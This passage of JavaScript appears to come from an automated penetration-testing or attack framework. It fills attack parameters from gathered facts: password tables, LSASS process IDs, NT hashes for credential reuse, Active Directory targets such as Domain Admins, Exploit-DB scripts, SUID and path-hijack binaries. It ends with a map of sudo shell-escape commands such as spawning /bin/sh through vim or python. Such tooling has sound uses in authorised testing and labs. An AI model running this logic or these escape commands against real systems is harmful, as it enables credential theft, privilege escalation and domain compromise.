      var sockFacts = fvals('privesc.screen_socket').concat(fvals('privesc.tmux_socket'));
      if (sockFacts[0] && (sockFacts[0].socket_path || sockFacts[0].path || sockFacts[0].socket)) {
        ctx.socket_path = String(sockFacts[0].socket_path || sockFacts[0].path || sockFacts[0].socket).trim();
      }
    }
    if (!ctx.vhd_path) {
      var vhdFacts = fvals('loot.vhd').concat(fvals('loot.backup_files')).concat(fvals('loot.files'));
      for (var vhi = 0; vhi < vhdFacts.length; vhi++) {
        var vhv = vhdFacts[vhi] || {};
        var vhdCand = vhv.vhd_path || vhv.path || vhv.file || (Array.isArray(vhv.files) ? vhv.files.find(function (f) { return /\.(?:vhd|vhdx|vmdk)$/i.test(String(f)); }) : '');
        if (vhdCand && /\.(?:vhd|vhdx|vmdk)$/i.test(String(vhdCand))) { ctx.vhd_path = String(vhdCand).trim(); break; }
      }
    }
    if (!ctx.db_file) {
      var dbFileFacts = fvals('db.sqlite_file').concat(fvals('loot.files')).concat(fvals('loot.material')).concat(fvals('web.file_leak')).concat(fvals('web.exposed_artifact'));
      for (var dbfi = dbFileFacts.length - 1; dbfi >= 0; dbfi--) {
        var dbfv = dbFileFacts[dbfi] || {};
        var isSqliteKind = String(dbfv.kind || '').toLowerCase() === 'sqlite';
        var dbfArr = Array.isArray(dbfv.files) ? dbfv.files.map(function (f) { return (f && typeof f === 'object') ? (f.url || f.path || f.file || f.name || '') : String(f || ''); }).filter(function (f) { return /\.(?:db|sqlite|sqlite3|s3db)(?:$|\?)/i.test(String(f)) || /\/(?:db|database)$/i.test(String(f)); }) : [];
        var dbfUrl = (dbfv.url && /^https?:\/\//i.test(String(dbfv.url))) ? String(dbfv.url).trim() : '';
        var dbfQual = dbfArr.filter(function (f) { return /[\\/]/.test(String(f)); });
        var dbfCand = dbfv.db_file || dbfUrl || dbfv.path || dbfv.file || (dbfQual.length ? dbfQual[dbfQual.length - 1] : (dbfArr.length ? dbfArr[dbfArr.length - 1] : ''));
        if (dbfCand && (isSqliteKind || /\.(?:db|sqlite|sqlite3|s3db)(?:$|\?)/i.test(String(dbfCand)) || (/^https?:\/\//i.test(String(dbfCand)) && /\/(?:db|database)$/i.test(String(dbfCand))))) {
          if (!ctx.db_file || (!/[\\/]/.test(ctx.db_file) && /[\\/]/.test(String(dbfCand)))) {
            ctx.db_file = String(dbfCand).trim();
            if (/[\\/]/.test(ctx.db_file)) break;
          }
        }
      }
    }
    if (!ctx.database) {
      var dbFacts = fvals('db.mysql_databases').concat(fvals('db.postgres_databases')).concat(fvals('db.mssql_databases')).concat(fvals('db.databases'));
      for (var dbi = 0; dbi < dbFacts.length; dbi++) {
        var dbv = dbFacts[dbi] || {};
        var dbList = Array.isArray(dbv.databases) ? dbv.databases : (dbv.database ? [dbv.database] : []);
        var pickDb = dbList.find(function (d) { return d && !/^(?:information_schema|performance_schema|sys|mysql|postgres|template0|template1|master|tempdb|model|msdb)$/i.test(String(d)); }) || dbList[0];
        if (pickDb) { ctx.database = String(pickDb).trim(); break; }
      }
    }
    if (!ctx.table) {
      var tblFacts = fvals('db.tables_listed').concat(fvals('db.tables')).concat(fvals('db.schema'));
      for (var tbi = tblFacts.length - 1; tbi >= 0; tbi--) {
        var tbv = tblFacts[tbi] || {};
        var tbList = Array.isArray(tbv.tables) ? tbv.tables : (tbv.table ? [tbv.table] : []);
        var cleanTb = tbList.map(function (t) { return String(t || '').trim(); }).filter(function (t) { return t && !/^sqlite_/i.test(t); });
        var pickTb = cleanTb.find(function (t) { return /^(?:users?|accounts?|members?|admins?|administrators?|logins?|auth|credentials?|creds?|passwords?|secrets?|staff|employees?|operators?)$/i.test(t); })
          || cleanTb.find(function (t) { return /user|account|admin|login|auth|cred|pass|member|secret/i.test(t); })
          || cleanTb[0];
        if (pickTb) { ctx.table = pickTb; break; }
      }
    }
    if (!ctx.gmsa_account) {
      var gmsaFacts = fvals('ad.gmsa');
      if (gmsaFacts[0] && (gmsaFacts[0].gmsa_account || gmsaFacts[0].account || gmsaFacts[0].name || gmsaFacts[0].sam)) {
        ctx.gmsa_account = String(gmsaFacts[0].gmsa_account || gmsaFacts[0].account || gmsaFacts[0].name || gmsaFacts[0].sam).trim().replace(/\$$/, '');
      }
    }
    if (!ctx.gpo_id) {
      var gpoFacts = fvals('ad.gpo_control');
      if (gpoFacts[0] && (gpoFacts[0].gpo_id || gpoFacts[0].id || gpoFacts[0].guid)) {
        ctx.gpo_id = String(gpoFacts[0].gpo_id || gpoFacts[0].id || gpoFacts[0].guid).trim();
      }
    }
    if ((ctx.group === undefined || ctx.group === '') && facts && facts.has && (facts.has('ad.acl_lead') || facts.has('ad.attack_paths') || facts.has('ad.control_paths'))) {
      ctx.group = 'Domain Admins';
    }
    if ((ctx.target_sam === undefined || ctx.target_sam === '') && facts && facts.has && (facts.has('ad.acl_lead') || facts.has('ad.attack_paths') || facts.has('ad.control_paths'))) {
      ctx.target_sam = ctx.group || ctx.user || 'Administrator';
    }
    if (!ctx.new_password) {
      ctx.new_password = (params && params.new_password) || 'Newp@ss123!';
    }
    if (!ctx.wordlist_or_pass) {
      ctx.wordlist_or_pass = ctx.password || ctx.wordlist || '/usr/share/wordlists/rockyou.txt';
    }
    if (!ctx.user) {
      var wuVals = fvals('web.users').concat(fvals('credential.candidate')).concat(fvals('host.users'));
      for (var wui = 0; wui < wuVals.length && !ctx.user; wui++) {
        var wuv = wuVals[wui] || {};
        var wuCand = wuv.user || wuv.username || (Array.isArray(wuv.users) && wuv.users[0]) || (Array.isArray(wuv.values) && wuv.values[0]) || '';
        if (wuCand && String(wuCand).trim()) {
          ctx.user = String(wuCand).trim();
          if (!ctx.username) ctx.username = ctx.user;
        }
      }
    }
    if (!ctx.target_user) {
      var KNOWN_GROUPS = {
        'domain admins': 1, 'enterprise admins': 1, 'administrators': 1,
        'exchange windows permissions': 1, 'account operators': 1, 'organization management': 1,
        'backup operators': 1, 'server operators': 1, 'dnsadmins': 1, 'print operators': 1,
        'group policy creator owners': 1, 'key admins': 1, 'enterprise key admins': 1,
        'domain users': 1, 'remote management users': 1, 'remote desktop users': 1
      };
      var curUserLower = String(ctx.user || ctx.username || '').toLowerCase();
      var _isUserTarget = function (cand) {
        var s = String(cand || '').trim().replace(/@.*$/, '');
        if (!s || s.indexOf(' ') >= 0 || s.charAt(s.length - 1) === '$') return false;
        var sl = s.toLowerCase();
        if (KNOWN_GROUPS[sl] || sl === curUserLower || sl === 'krbtgt' || sl === 'guest' || sl === 'defaultaccount') return false;
        if (ctx.dc_netbios && sl === String(ctx.dc_netbios).toLowerCase()) return false;
        if (ctx.hostname && sl === String(ctx.hostname).split('.')[0].toLowerCase()) return false;
        return true;
      };
      var pickedUser = '';
      var aclVals = fvals('ad.acl_lead');
      for (var aui = 0; aui < aclVals.length && !pickedUser; aui++) {
        var atgts = (aclVals[aui] && aclVals[aui].targets) || [];
        for (var auj = 0; auj < atgts.length; auj++) {
          if (_isUserTarget(atgts[auj])) { pickedUser = String(atgts[auj]).trim().replace(/@.*$/, ''); break; }
        }
      }
      if (!pickedUser) {
        var apVals = fvals('ad.attack_paths');
        for (var api = 0; api < apVals.length && !pickedUser; api++) {
          var faObj = (apVals[api] && (apVals[api].first_abuse || apVals[api].first_action)) || {};
          if ((!faObj.kind || faObj.kind === 'user' || faObj.kind === 'object') && _isUserTarget(faObj.target)) {
            pickedUser = String(faObj.target).trim().replace(/@.*$/, '');
            break;
          }
        }
      }
      if (!pickedUser) {
        var ulVals = fvals('ad.user_list');
        for (var uli = 0; uli < ulVals.length && !pickedUser; uli++) {
          var ulist = (ulVals[uli] && ulVals[uli].users) || [];
          for (var ulj = 0; ulj < ulist.length; ulj++) {
            if (_isUserTarget(ulist[ulj])) { pickedUser = String(ulist[ulj]).trim().replace(/@.*$/, ''); break; }
          }
        }
      }
      ctx.target_user = pickedUser || 'Administrator';
    }
    if (!ctx.edb_id || !ctx.edb_file || !ctx.edb_path) {
      var edbItems = [];
      fvals('exploit.script_inspected').concat(fvals('exploit.edb_candidate')).forEach(function (ev) {
        if (!ev || typeof ev !== 'object') return;
        edbItems.push(ev);
        ['candidates', 'exploits', 'matches'].forEach(function (arrKey) {
          if (Array.isArray(ev[arrKey])) {
            ev[arrKey].forEach(function (sub) { if (sub && typeof sub === 'object') edbItems.push(sub); });
          }
        });
      });
      var foundEdbId = ctx.edb_id ? String(ctx.edb_id).trim() : '';
      var foundEdbFile = ctx.edb_file ? String(ctx.edb_file).trim() : '';
      var foundEdbPath = ctx.edb_path ? String(ctx.edb_path).trim() : '';
      var foundEdbExt = '';
      for (var edi = 0; edi < edbItems.length; edi++) {
        var edv = edbItems[edi];
        var rawEdbId = edv.edb_id || edv.edbId || edv.exploit_id || edv.id || '';
        var normEdbId = rawEdbId ? String(rawEdbId).trim().replace(/^edb(?:-id)?[:\s-]*/i, '') : '';
        var rawEdbPath = edv.edb_path || edv.edbPath || edv.full_path || edv.fullPath || edv.script_path || edv.path || '';
        var rawEdbFile = edv.edb_file || edv.edbFile || edv.filename || edv.file || edv.script || '';
        if (!rawEdbPath && rawEdbFile && /[\\\/]/.test(String(rawEdbFile))) rawEdbPath = String(rawEdbFile);
        var cleanEdbFile = rawEdbFile ? String(rawEdbFile).trim().replace(/^.*[\\\/]/, '') : '';
        if (!cleanEdbFile && rawEdbPath) cleanEdbFile = String(rawEdbPath).trim().replace(/^.*[\\\/]/, '');
        if (!normEdbId && cleanEdbFile) {
          var idMatch = /^(?:edb[_-]?)?(\d{3,7})(?:\.[A-Za-z0-9]+)?$/i.exec(cleanEdbFile);
          if (idMatch) normEdbId = idMatch[1];
        }
        if (!foundEdbId && normEdbId) foundEdbId = normEdbId;
        var isGenericEdbFallback = /^exploit\.[A-Za-z0-9]+$/i.test(cleanEdbFile);
        if ((!foundEdbFile || (/^exploit\.[A-Za-z0-9]+$/i.test(foundEdbFile) && !isGenericEdbFallback)) && cleanEdbFile && (!foundEdbId || !normEdbId || normEdbId === foundEdbId)) foundEdbFile = cleanEdbFile;
        if (!foundEdbPath && rawEdbPath && !/^exploit\.[A-Za-z0-9]+$/i.test(String(rawEdbPath).trim()) && (!foundEdbId || !normEdbId || normEdbId === foundEdbId)) foundEdbPath = String(rawEdbPath).trim();
        if (!foundEdbExt && (edv.ext || edv.extension)) foundEdbExt = String(edv.ext || edv.extension).trim().replace(/^\./, '');
      }
      if (!foundEdbPath) {
        for (var edp = 0; edp < edbItems.length; edp++) {
          var epVal = edbItems[edp].edb_path || edbItems[edp].edbPath || edbItems[edp].full_path || edbItems[edp].fullPath || edbItems[edp].script_path || edbItems[edp].path || '';
          if (epVal) { foundEdbPath = String(epVal).trim(); break; }
        }
      }
      if (!foundEdbFile && foundEdbPath) foundEdbFile = foundEdbPath.replace(/^.*[\\\/]/, '');
      if (!foundEdbFile && foundEdbId && foundEdbExt) foundEdbFile = foundEdbId + '.' + foundEdbExt;
      if (!foundEdbPath && foundEdbFile) foundEdbPath = foundEdbFile;
      if (!ctx.edb_id && foundEdbId) ctx.edb_id = foundEdbId;
      if (!ctx.edb_file && foundEdbFile) ctx.edb_file = foundEdbFile;
      if (!ctx.edb_path && foundEdbPath) ctx.edb_path = foundEdbPath;
    }
    if (!ctx.custom_bin) {
      var cbItems = [];
      var pushCbTier = function (arr, tier) {
        (arr || []).forEach(function (cv) {
          if (!cv) return;
          if (typeof cv === 'string') { cbItems.push({ v: cv, tier: tier }); return; }
          cbItems.push({ v: cv, tier: tier });
          ['candidates', 'binaries', 'artifacts', 'paths', 'files', 'items'].forEach(function (ak) {
            if (Array.isArray(cv[ak])) cv[ak].forEach(function (sub) { if (sub) cbItems.push({ v: sub, tier: tier }); });
          });
        });
      };
      pushCbTier(fvals('privesc.custom_binary'), 0);
      pushCbTier(fvals('host.custom_artifact'), 1);
      pushCbTier(fvals('privesc.library_or_script_hijack'), 2);
      var _isNonExecRootDir = function (p) {
        var s = String(p || '').trim();
        return /^[A-Za-z]:\\(?:inetpub|setup|xampp|wamp\d*|laragon|windows\.old)(?:\\)?$/i.test(s)
          || (/^[A-Za-z]:\\[^\\]+$/i.test(s) && !/\.[A-Za-z0-9]{1,8}$/.test(s));
      };
      var cbPrivRank = function (cbv, tier) {
        if (tier > 0) return 10 + tier;
        if (!cbv || typeof cbv === 'string') return 1;
        var ra = String(cbv.run_as || cbv.start_name || '').trim();
        if (/^(?:localsystem|system|nt authority\\system)$/i.test(ra) || /^nt service\\/i.test(ra)) return 0;
        var ru = ra.toLowerCase().replace(/^.*\\/, '').split('@')[0];
        var cu = String(ctx.user || '').toLowerCase().replace(/^.*\\/, '').split('@')[0];
        if (ru && cu && ru === cu) return 3;
        return cbv.service ? 1 : 2;
      };
      var cbBestPick = '', cbBestRank = 99;
      for (var cbi = 0; cbi < cbItems.length; cbi++) {
        var cbv = cbItems[cbi].v;
        var cbTier = cbItems[cbi].tier;
        var cbPick = typeof cbv === 'string'
          ? cbv
          : (cbv.custom_bin || cbv.customBin || cbv.via_binary || cbv.path || cbv.full_path || cbv.fullPath || cbv.file || cbv.artifact || cbv.exe || cbv.binary || cbv.bin || cbv.command || cbv.target || cbv.name || '');
        var cbStr = String(cbPick || '').trim();
        if (!cbStr) continue;
        if (cbTier === 1 && _isNonExecRootDir(cbStr)) continue;
        var crk = cbPrivRank(cbv, cbTier);
        if (!cbBestPick || crk < cbBestRank) {
          cbBestPick = cbStr;
          cbBestRank = crk;
          if (crk === 0) break;
        }
      }
      if (cbBestPick) ctx.custom_bin = cbBestPick;
    }
    if (!ctx.custom_bin_posix && ctx.custom_bin) {
      ctx.custom_bin_posix = String(ctx.custom_bin).replace(/\\/g, '/');
    }
    if (!ctx.custom_bin_dir && ctx.custom_bin) {
      var cbRef = String(ctx.custom_bin);
      var cbSlash = Math.max(cbRef.lastIndexOf('/'), cbRef.lastIndexOf('\\'));
      if (cbSlash > 0) ctx.custom_bin_dir = cbRef.slice(0, cbSlash);
      else if (cbSlash === 0) ctx.custom_bin_dir = '/';
    }
    if (!ctx.custom_bin_name && ctx.custom_bin) {
      ctx.custom_bin_name = String(ctx.custom_bin).replace(/^.*[\\/]/, '');
    }
    var phFactsForCtx = fvals('privesc.path_hijack').concat(fvals('privesc.path_hijack_candidate'));
    for (var phi = 0; phi < phFactsForCtx.length; phi++) {
      var phv = phFactsForCtx[phi] || {};
      var phCmd = phv.hijack_bin || phv.hijack_cmd || phv.relative_cmd || phv.command || phv.hijack_name || (phv.via_script ? phv.binary : '');
      if (phCmd) {
        if (!ctx.hijack_name) ctx.hijack_name = String(phCmd).trim();
        if (!ctx.hijack_cmd) ctx.hijack_cmd = String(phCmd).trim();
        if (!ctx.relative_cmd) ctx.relative_cmd = String(phCmd).trim();
      }
      var phVia = phv.via_binary || ((phv.hijack_bin || phv.command || phv.relative_cmd || phv.hijack_name) ? phv.binary : '');
      if (phVia) {
        if (!ctx.suid_bin) ctx.suid_bin = String(phVia).trim();
        if (!ctx.suid_binary) ctx.suid_binary = String(phVia).trim();
      }
    }
    if (!ctx.suid_bin) {
      var sbItems = [];
      fvals('privesc.suid_candidate').concat(fvals('privesc.suid')).concat(fvals('privesc.suid_binary')).concat(fvals('privesc.custom_binary')).forEach(function (sv) {
        if (!sv) return;
        if (typeof sv === 'string') { sbItems.push(sv); return; }
        sbItems.push(sv);
        ['paths', 'binaries', 'files', 'items'].forEach(function (ak) {
          if (Array.isArray(sv[ak])) sv[ak].forEach(function (sub) { if (sub) sbItems.push(sub); });
        });
      });
      var firstSbPick = '', gtfoSbPick = '';
      var hasGtfoKnownFn = !!(root.OBOL && root.OBOL.resolve && typeof root.OBOL.resolve.gtfoKnown === 'function');
      for (var sbi = 0; sbi < sbItems.length; sbi++) {
        var sbv = sbItems[sbi];
        var sbPick = typeof sbv === 'string'
          ? sbv
          : (sbv.suid_bin || sbv.suidBin || sbv.path || sbv.full_path || sbv.fullPath || sbv.file || sbv.binary || sbv.bin || '');
        var sbCand = String(sbPick || '').trim();
        if (!sbCand) continue;
        if (!firstSbPick) firstSbPick = sbCand;
        if (hasGtfoKnownFn && root.OBOL.resolve.gtfoKnown(sbCand)) { gtfoSbPick = sbCand; break; }
      }
      if (gtfoSbPick || firstSbPick) ctx.suid_bin = gtfoSbPick || firstSbPick;
    }
    if (ctx.suid_bin && !ctx.suid_binary) ctx.suid_binary = ctx.suid_bin;
    if (ctx.hijack_name && !ctx.hijack_cmd) ctx.hijack_cmd = ctx.hijack_name;
    if (ctx.hijack_name && !ctx.relative_cmd) ctx.relative_cmd = ctx.hijack_name;
    var svcBinFacts = fvals('host.service_binary');
    for (var sbfi = 0; sbfi < svcBinFacts.length; sbfi++) {
      var sbf = svcBinFacts[sbfi] || {};
      var sbfDir = String(sbf.bin_dir || sbf.binDir || sbf.dir || '').trim();
      var sbfSvc = String(sbf.service || '').toLowerCase();
      if (sbfDir) {
        if ((sbfSvc === 'mysql' || sbfSvc === 'mariadb') && !ctx.mysql_bin_dir) ctx.mysql_bin_dir = sbfDir;
        if ((sbfSvc === 'postgresql' || sbfSvc === 'postgres') && !ctx.psql_bin_dir) ctx.psql_bin_dir = sbfDir;
      }
    }
    if (!ctx.source_path || !ctx.app_base_path) {
      var srcItems = [];
      fvals('web.source_disclosed').concat(fvals('web.manifest_disclosed')).concat(fvals('config.review')).forEach(function (sv) {
        if (!sv) return;
        if (typeof sv === 'string') { srcItems.push({ path: sv }); return; }
        srcItems.push(sv);
        ['paths', 'files', 'manifests', 'items'].forEach(function (ak) {
          if (Array.isArray(sv[ak])) {
            sv[ak].forEach(function (sub) {
              if (!sub) return;
              srcItems.push(typeof sub === 'string' ? { path: sub } : sub);
            });
          }
        });
      });
      fvals('exploit.script_inspected').concat(fvals('http.path')).forEach(function (hv) {
        if (!hv || typeof hv !== 'object') return;
        if (hv.source_path || hv.sourcePath || hv.manifest_path || hv.manifestPath || hv.app_base_path || hv.appBasePath) {
          srcItems.push(hv);
        }
      });
      var foundSrcPath = ctx.source_path ? String(ctx.source_path).trim() : '';
      var foundBasePath = ctx.app_base_path ? String(ctx.app_base_path).trim() : '';
      for (var sri = 0; sri < srcItems.length; sri++) {
        var srv = srcItems[sri];
        if (!foundSrcPath) {
          var rawSp = srv.source_path || srv.sourcePath || srv.manifest_path || srv.manifestPath || srv.target_path || srv.remote_path || srv.file_path || srv.path || srv.file || srv.uri || srv.endpoint || srv.url || '';
          if (rawSp && String(rawSp).trim()) {
            var spClean = String(rawSp).trim();
            var urlPathMatch = /^https?:\/\/[^\/]+(\/.*)$/i.exec(spClean);
            if (urlPathMatch) spClean = urlPathMatch[1];
            else if (/^https?:\/\/[^\/]+$/i.test(spClean)) spClean = '/';
            foundSrcPath = spClean;
          }
        }
        if (!foundBasePath) {
          var rawBp = srv.app_base_path || srv.appBasePath || srv.base_path || srv.basePath || srv.app_root || srv.appRoot || srv.docroot || srv.webroot || srv.root_dir || srv.dir || srv.directory || '';
          if (rawBp && String(rawBp).trim()) foundBasePath = String(rawBp).trim();
        }
        if (foundSrcPath && foundBasePath) break;
      }
      if (!foundBasePath && foundSrcPath) {
        if (foundSrcPath.indexOf('/') >= 0) {
          var trimmedSp = foundSrcPath.replace(/\/+$/, '');
          var lastSlash = trimmedSp.lastIndexOf('/');
          foundBasePath = lastSlash > 0 ? trimmedSp.slice(0, lastSlash) : '/';
        } else if (foundSrcPath.indexOf('\\') >= 0) {
          var trimmedWin = foundSrcPath.replace(/\\+$/, '');
          var lastBs = trimmedWin.lastIndexOf('\\');
          if (lastBs > 0) foundBasePath = trimmedWin.slice(0, lastBs);
        } else {
          foundBasePath = '/';
        }
      }
      if (!ctx.source_path && foundSrcPath) ctx.source_path = foundSrcPath;
      if (!ctx.app_base_path && foundBasePath) ctx.app_base_path = foundBasePath;
    }
    if (!ctx.ssh_key_path || !ctx.ssh_user) {
      if (_sshSelCtx.hasKeys || _sshSelCtx.isProven) {
        if (!ctx.ssh_key_path) ctx.ssh_key_path = _sshSelCtx.keyPath || ctx.keyfile || 'id_rsa';
        var bestKeyUser = _sshSelCtx.user;
        if (bestKeyUser && !ctx.ssh_user) ctx.ssh_user = bestKeyUser;
        if (opts && opts.action && (opts.action.id === 'ssh-key-login' || opts.action.id === 'ssh-key-troubleshoot') && bestKeyUser) {
          ctx.user = bestKeyUser;
          ctx.username = ctx.user;
        } else if (!ctx.user && !isExplicitAnon) {
          var fallbackKeyUser = bestKeyUser || (opts && opts.action && opts.action.id === 'ssh-key-login' ? 'root' : '');
          if (fallbackKeyUser) {
            ctx.user = fallbackKeyUser;
            if (!ctx.username) ctx.username = fallbackKeyUser;
          }
        }
      }
    }
    if (!ctx.reuse_user || !ctx.reuse_secret) {
      var reuseVals = fvals('credential.reuse_candidate');
      fvals('credential.available').forEach(function (av) {
        if (av && av.unvalidatedOnTarget && av.reuseFrom) reuseVals = reuseVals.concat([av]);
      });
      if (reuseVals.length) {
        var failedUsers = Object.create(null);
        fvals('blocker.logon_failure').forEach(function (bv) {
          var bu = String((bv && (bv.user || bv.username || bv.principal)) || '').trim().toLowerCase().replace(/^.*\\/, '');
          if (bu) failedUsers[bu] = (failedUsers[bu] || 0) + 1;
        });
        var activeUserLower = String(ctx.user || ctx.username || '').trim().toLowerCase();
        var scoredCands = [];
        var keyOnlyUser = '';
        for (var rci = 0; rci < reuseVals.length; rci++) {
          var rcv = reuseVals[rci] || {};
          var rUser = String(rcv.reuse_user || rcv.user || rcv.username || '').trim();
          var rPw = rcv.reuse_secret != null && rcv.reuse_secret !== ''
            ? String(rcv.reuse_secret)
            : (rcv.password != null && rcv.password !== '' ? String(rcv.password) : (rcv.secret != null && rcv.secret !== '' ? String(rcv.secret) : ''));
          var rNt = String(rcv.nthash || rcv.hash || '').trim();
          var rSec = rPw || rNt;
          if (rUser && rSec) {
            scoredCands.push({
              user: rUser,
              secret: rSec,
              isNtOnly: !rPw && /^[0-9a-f]{32}$/i.test(rNt),
              fails: failedUsers[rUser.toLowerCase()] || 0,
              matchesActive: activeUserLower && rUser.toLowerCase() === activeUserLower ? 1 : 0,
              idx: rci
            });
          } else if (rUser && !keyOnlyUser) {
            keyOnlyUser = rUser;
          }
        }
        if (scoredCands.length) {
          scoredCands.sort(function (a, b) {
            if (a.fails !== b.fails) return a.fails - b.fails;
            if (b.matchesActive !== a.matchesActive) return b.matchesActive - a.matchesActive;
            return a.idx - b.idx;
          });
          if (!ctx.reuse_user) ctx.reuse_user = scoredCands[0].user;
          if (!ctx.reuse_secret) {
            ctx.reuse_secret = scoredCands[0].secret;
            if (scoredCands[0].isNtOnly) ctx._reuseSecretIsNtHash = true;
          }
        } else if (!ctx.reuse_user && keyOnlyUser) {
          ctx.reuse_user = keyOnlyUser;
        }
      }
    }
    if (!ctx.backup_archive) {
      var baFacts = fvals('privesc.cron_wildcard').concat(fvals('privesc.wildcard_injection')).concat(fvals('privesc.backup_files'));
      for (var bai = 0; bai < baFacts.length; bai++) {
        var bav = baFacts[bai] || {};
        var baCand = bav.backup_archive || bav.archive || bav.target_archive || ((bav.path || bav.file) && /\.(?:tar|tgz|gz|zip|7z|bz2|xz)$/i.test(String(bav.path || bav.file)) ? (bav.path || bav.file) : '');
        if (baCand) { ctx.backup_archive = String(baCand).trim(); break; }
      }
      if (!ctx.backup_archive && ctx.archive) ctx.backup_archive = ctx.archive;
    }
    if (!ctx.path || !ctx.file_path) {
      var docPool = fvals('loot.material').concat(fvals('privesc.backup_files')).concat(fvals('smb.readable_share')).concat(fvals('loot.files'));
      for (var dpi = 0; dpi < docPool.length; dpi++) {
        var dpv = docPool[dpi] || {};
        var dpArr = Array.isArray(dpv.files) ? dpv.files.map(function (f) { return (f && typeof f === 'object') ? (f.path || f.file || f.name || '') : String(f || ''); }) : [];
        if (dpv.path || dpv.file || dpv.file_path) dpArr.unshift(String(dpv.file_path || dpv.path || dpv.file));
        for (var dpj = 0; dpj < dpArr.length; dpj++) {
          var dpf = String(dpArr[dpj] || '').trim();
          if (!dpf) continue;
          if (/\.(?:mdb|accdb)$/i.test(dpf) && (!ctx.path || (!/[\\/]/.test(ctx.path) && /[\\/]/.test(dpf)))) ctx.path = dpf;
          if (/\.(?:docm|xlsm|pptm|dotm|doc|xls|ppt)$/i.test(dpf) && (!ctx.file_path || (!/[\\/]/.test(ctx.file_path) && /[\\/]/.test(dpf)))) ctx.file_path = dpf;
        }
      }
    }
    if (!ctx.lsass_pid) {
      var lsFacts = fvals('host.lsass_pid').concat(fvals('host.processes'));
      for (var lpi = 0; lpi < lsFacts.length; lpi++) {
        var lpv = lsFacts[lpi] || {};
        if (lpv.lsass_pid || (lpv.pid && /lsass/i.test(String(lpv.name || lpv.process || 'lsass')))) {
          ctx.lsass_pid = String(lpv.lsass_pid || lpv.pid).trim();
          break;
        }
        if (Array.isArray(lpv.processes)) {
          var lsItem = lpv.processes.find(function (p) { return p && /lsass/i.test(String(p.name || p.image || p.cmd || '')) && p.pid; });
          if (lsItem) { ctx.lsass_pid = String(lsItem.pid).trim(); break; }
        }
      }
    }
    if (!ctx.root_device) {
      var bdFacts = fvals('host.block_devices').concat(fvals('privesc.privileged_group'));
      for (var bdi = 0; bdi < bdFacts.length; bdi++) {
        var bdv = bdFacts[bdi] || {};
        if (bdv.root_device || bdv.device) { ctx.root_device = String(bdv.root_device || bdv.device).trim(); break; }
      }
    }
    if (!ctx.suid_root_shell) {
      var suidShellFacts = fvals('access.root').concat(fvals('access.admin')).concat(fvals('foothold.linux'));
      for (var ssi = suidShellFacts.length - 1; ssi >= 0; ssi--) {
        var ssv = suidShellFacts[ssi] || {};
        if (ssv.helper_bin) { ctx.suid_root_shell = String(ssv.helper_bin).trim(); break; }
      }
      if (!ctx.suid_root_shell) {
        var srActs = (opts && Array.isArray(opts.activities))
          ? opts.activities
          : ((resolved && resolved.engagement && Array.isArray(resolved.engagement.activities)) ? resolved.engagement.activities
            : ((root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active() && Array.isArray(root.OBOL.store.active().activities)) ? root.OBOL.store.active().activities : []));
        for (var sri2 = 0; sri2 < srActs.length; sri2++) {
          var sra = srActs[sri2];
          if (!sra || (tgt && !_actMatchesTarget(sra, tgt))) continue;
          var sraCombo = String(sra.command || sra.dispatch || '') + '\n' + String(sra.stdout || sra.output || '');
          var srm = /(\/(?:tmp|var\/tmp|dev\/shm)\/(?:\.?root(?:bash|shell)|rootshell))\b/i.exec(sraCombo);
          if (srm && srm[1]) { ctx.suid_root_shell = srm[1]; break; }
        }
      }
    }
    if (!ctx.core) {
      var solrFacts = fvals('web.solr_cores').concat(fvals('vuln.solr'));
      for (var sci = 0; sci < solrFacts.length; sci++) {
        var scv = solrFacts[sci] || {};
        var sCore = scv.core || (Array.isArray(scv.cores) && scv.cores[0]) || '';
        if (sCore) { ctx.core = String(sCore).trim(); break; }
      }
    }
    if (!ctx.hash) {
      var hPool = fvals('blocker.hash_format').concat(fvals('hash.crackable')).concat(fvals('hash.ntlm')).concat(fvals('hash.netntlmv2')).concat(fvals('hash.kerberoast')).concat(fvals('hash.asrep'));
      for (var hpi = 0; hpi < hPool.length; hpi++) {
        var hpv = hPool[hpi] || {};
        var hCand = hpv.hash || hpv.sample || hpv.value || (Array.isArray(hpv.hashes) && hpv.hashes[0]) || '';
        if (hCand) { ctx.hash = String(hCand).trim(); break; }
      }
      if (!ctx.hash && ctx.nthash) ctx.hash = ctx.nthash;
    }
    if (!ctx.sudo_command) {
      var cleanSudoRuleCmd = function (rawCmd) {
        return String(rawCmd || '')
          .replace(/^\s*(?:User\s+\S+[^:\r\n]*:\s*)?(?:\([^)\r\n]*\)\s*)?(?:(?:NOPASSWD|PASSWD|SETENV|NOSETENV|EXEC|NOEXEC|LOG_INPUT|LOG_OUTPUT)\s*:\s*)+/i, '')
          .trim();
      };
      var ldFacts = fvals('privesc.ld_preload').concat(fvals('privesc.sudo_rights')).concat(fvals('privesc.sudo_binary'));
      for (var ldi = 0; ldi < ldFacts.length; ldi++) {
        var ldv = ldFacts[ldi] || {};
        var candList = [
          ldv.sudo_command,
          ldv.command,
          ldv.binary,
          Array.isArray(ldv.binaries) ? ldv.binaries[0] : '',
          Array.isArray(ldv.commands) ? ldv.commands[0] : '',
          Array.isArray(ldv.entries) ? ldv.entries[0] : ''
        ];
        for (var lci = 0; lci < candList.length; lci++) {
          var scCmd = cleanSudoRuleCmd(candList[lci]);
          if (scCmd && !/^\(?ALL\)?$/i.test(scCmd) && !/^env_keep/i.test(scCmd)) {
            ctx.sudo_command = scCmd;
            break;
          }
        }
        if (ctx.sudo_command) break;
      }
      if (!ctx.sudo_command && ctx.binary) ctx.sudo_command = ctx.binary;
    }
    if (!ctx.service && ctx.sudo_command) {
      var svcM = /\bsystemctl\s+(?:status|restart|start|stop)\s+([^\s;|&]+)/i.exec(String(ctx.sudo_command));
      if (svcM && svcM[1]) ctx.service = svcM[1];
    }
    if (!ctx.gtfobins_sudo && (ctx.binary || ctx.sudo_command)) {
      var gBin = String(ctx.binary || String(ctx.sudo_command).split(/\s+/)[0] || '').trim();
      var gKey = gBin.split('/').pop().toLowerCase();
      var gSudoMap = {
        vi: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        vim: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        rvim: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        rview: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        view: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        ex: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        vimdiff: 'sudo ' + gBin + ' -c \':!/bin/sh\'',
        python: 'sudo ' + gBin + ' -c \'import os; os.system("/bin/sh")\'',
        python2: 'sudo ' + gBin + ' -c \'import os; os.system("/bin/sh")\'',
